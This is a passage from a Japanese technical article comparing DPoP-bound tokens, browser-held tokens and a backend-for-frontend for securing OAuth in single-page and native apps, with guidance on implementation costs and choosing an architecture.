- **クライアントでの Proof の生成**: すべてのリクエストで JWT を作って署名する。IdP の SDK が対応していれば任せられるが，自分たちの API への呼び出しにも Proof が要る。`htu` の正規化（クエリやフラグメントを除く）を間違えると検証に失敗する
- **時計のずれ**: `iat` の許容幅を決める。端末の時計が大きくずれていると，正規のリクエストが拒否される

### `jti` を記録するなら，API のリクエストごとに状態が要る

ログなどから漏れた Proof の再送を確実に防ぐには，**受け取った `jti` を，`iat` の許容幅の間は記録しておく必要があります。**

記録すると，API のリクエストのたびに Redis などの共有ストアへの書き込みが発生します。署名付きの JWT をストアなしで検証していた API なら，ステートレスではなくなります。

### API 側の nonce

XSS が止まった後の被害まで縮めたいなら，API 側の nonce も必要です。そのぶん，以下のコストが加わります。

- **nonce の発行と検証**: API が nonce を払い出し，Proof に含まれる nonce が有効かを確かめる。タイムスタンプを署名・暗号化した値を nonce にすればサーバーに状態を持たずに済むが，それでも有効期間と鍵の管理は必要になる
- **クライアントの追従処理**: `use_dpop_nonce` エラーが返ったら，新しい nonce で Proof を作り直して再送する。成功したレスポンスの `DPoP-Nonce` ヘッダでも nonce を更新する。nonce の有効期間を短くするほど安全になるが，そのぶん再送が増える

### 運用と周辺の設定

- **IdP の対応**: 使っている IdP が DPoP に対応しているか，どのプランや設定で使えるかを確かめる
- **リバースプロキシやロードバランサとの相性**: API が `htu` を検証するには，クライアントから見た URL を復元する必要がある。TLS 終端やパスの書き換えがあると，`X-Forwarded-*` ヘッダの扱いを正しく設定しないと検証に失敗する
- **CORS**: API が別オリジンなら，`DPoP` ヘッダを `Access-Control-Allow-Headers` に加える必要がある。nonce を使うなら，`DPoP-Nonce` と，`use_dpop_nonce` エラーを返す `WWW-Authenticate` を `Access-Control-Expose-Headers` に加える必要もある

## C のコスト

- **BFF というサーバー**: 静的ホスティングだけで済んでいた SPA に，サーバーとセッションストアの運用が加わる
- **同じ site の制約**: Cookie で認証するので，BFF を SPA と同じ site に置く必要がある
- **CSRF 対策**: BFF のすべての状態変更系のエンドポイントに適用する
- **API 呼び出しの中継**: ブラウザからの API 呼び出しがすべて BFF を経由するので，レイテンシと BFF の負荷が増える

一方で，ブラウザからトークンを扱うコードが消えるので，SDK によるトークンの保管，ローテーションの追従，タブ間の競合への対処などは不要になります。

# ネイティブアプリの場合

ネイティブアプリは，以下の 2 点がブラウザの SPA と違います。

- **XSS がほぼない。** ネイティブアプリは外部の HTML やスクリプトを実行しないので，ブラウザで DPoP が弱かった最大の理由（XSS がその場で鍵を使えてしまう）がほぼ消える
- **鍵をハードウェアに置ける。** Secure Enclave や Android Keystore（StrongBox）の鍵は端末の外に持ち出せないので，トークンがログやクラッシュレポート，端末のバックアップから漏れても，鍵がなければ使えない

そのため，SPA で残っていた Proof の作り溜めや，攻撃者の鍵でのログインし直しは，ほぼ問題になりません。一方で，サンドボックスがあるので，そもそもトークンが盗まれる経路はブラウザより少なめです。RFC 9700 の推奨（SHOULD）からは外れますが，多くのアプリでは Bearer のトークンでも十分です。**金融系など，トークンの漏洩にも備えたいアプリでは，ハードウェアの鍵に紐付けた DPoP を検討してください。**

:::message alert
WebView で外部のコンテンツを表示し，JavaScript とアプリをつなぐブリッジを持っている場合や，Capacitor や Cordova などのハイブリッドアプリは例外です。中身が Web なので，XSS の議論がそのまま当てはまります。
:::

# どの構成を選ぶか

## BFF を置けるなら，まず C

XSS に対しては C が最も強く，DPoP を入れた B でも残る 2 つの穴（アクセストークン用の Proof の作り溜め，攻撃者の鍵でのログインし直し）がありません。RFC 10017 も BFF を強く推奨しています。サーバーを 1 つ運用できるなら，まず C を検討してください。

## SPA がトークンを持つしかないなら，B は入れる価値がある

静的ホスティングだけで運用したい，BFF を SPA と同じ site に置けないなどの理由で A か B を選ぶなら，**DPoP を入れる価値があります。** 窃取されたリフレッシュトークンの悪用という，A の一番大きな穴を塞げるからです。

その場合は，以下も行ってください。

- **自分たちの API で Proof を正しく検証し，失敗側のテストを書く**
- **アクセストークンの有効期限を短く保つ。** nonce を使わないなら，ここが XSS が止まった後の被害の上限になる。RFC 9449 も，nonce を使わないなら長命なアクセストークンを発行すべきでない（SHOULD NOT）としている[^rfc9449-long]
- **XSS が止まった後の被害まで縮めたいなら，API 側の nonce まで入れる**
- **攻撃者の鍵でのログインし直しは残ると理解しておく。** IdP のログインセッションを短くすれば機会は減らせるが，ブラウザにトークンを置く限り塞ぎきれない

[^rfc9449-long]: [RFC 9449 Section 11.2](https://www.rfc-editor.org/rfc/rfc9449#section-11.2)

## FAPI 2.0 などの要件がある

金融系などで使われる FAPI 2.0 Security Profile は，アクセストークンに送信者制約（DPoP または mTLS）を求めています。ただし，SPA のような公開クライアントは対象外です[^fapi2]。従う必要があるなら，**C の BFF と API の間で DPoP や mTLS を使う**構成になります。

[^fapi2]: [FAPI 2.0 Security Profile Section 5.3.2.1](https://openid.net/specs/fapi-security-profile-2_0-final.html): "shall only support confidential clients as defined in [RFC6749]"

# コラム: リフレッシュトークンを HttpOnly Cookie に置く

A と C の中間として，**IdP とのやりとりはバックエンドが行い，アクセストークンだけを SPA に渡す**構成もあります。RFC 10017 では Token-Mediating Backend と呼ばれています。

DPoP を使わなくても，リフレッシュトークンの窃取と，攻撃者の鍵でのログインし直しを防げます。ただし，アクセストークンはブラウザに渡るので，XSS に盗まれれば A と同じく有効期限まで使われます。

ブラウザとの間の Cookie に，自前で発行するリフレッシュトークンを入れる形の作り方は，別の記事にまとめました。

https://zenn.dev/yumemi_inc/articles/refresh-token-in-httponly-cookie

# まとめ

- **BFF を置けるなら，まず BFF を検討しよう。** ブラウザにトークンを置かないので，DPoP を入れた構成よりも XSS に強い
- **SPA がトークンを持つしかないなら，DPoP は入れる価値がある。** XSS で窃取されたリフレッシュトークンの悪用と，ログなどから漏れたトークンの悪用を防げる
- **DPoP を入れても，XSS に対しては穴が 2 つ残る。** アクセストークン用の Proof の作り溜めは API 側の nonce で縮められるが，攻撃者の鍵でのログインし直しはブラウザだけでは塞ぎきれない
- **DPoP は，実装を誤っても A に退行するだけだが，誤っていることに気づきにくい。** 自分たちの API の Proof の検証は，失敗側のテストで確かめる
- XSS が動いている間のなりすまし操作は，どの構成でも防げない。XSS 対策はどの構成でも要る
- IdP も OAuth も使っていないなら，DPoP は検討の対象外で，セッション認証（必要なら DBSC）で足りる
- ネイティブアプリでは，XSS がほぼなく鍵をハードウェアに置けるので，DPoP の弱点がほぼなくなる

https://www.rfc-editor.org/rfc/rfc9449

https://www.rfc-editor.org/rfc/rfc9700

https://www.rfc-editor.org/rfc/rfc10017
